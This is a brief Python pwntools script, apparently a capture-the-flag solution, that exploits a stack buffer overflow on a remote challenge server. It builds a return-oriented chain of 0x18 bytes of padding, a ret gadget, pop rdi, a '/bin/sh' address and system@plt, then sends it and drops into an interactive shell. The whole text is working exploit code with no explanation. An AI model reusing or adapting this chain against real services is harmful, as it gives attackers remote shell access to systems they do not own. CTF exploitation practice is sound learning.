from pwn import *
context(log_level = 'debug')

# _system	.plt	0000000000400430	00000006			R	.	.	.	.	.	.	T	.	.

pop_rdi_ = 0x4005e3
ret_ = 0x400416
sys_ = 0x400430
bin_sh_ = 0x400540 + 1

payload = b'a' * (0x10 + 0x8) + p64(ret_) + p64(pop_rdi_) + p64(bin_sh_) + p64(sys_)

q = remote('node4.anna.nssnode.cn', 20207)

q.sendline(payload)
q.interactive()
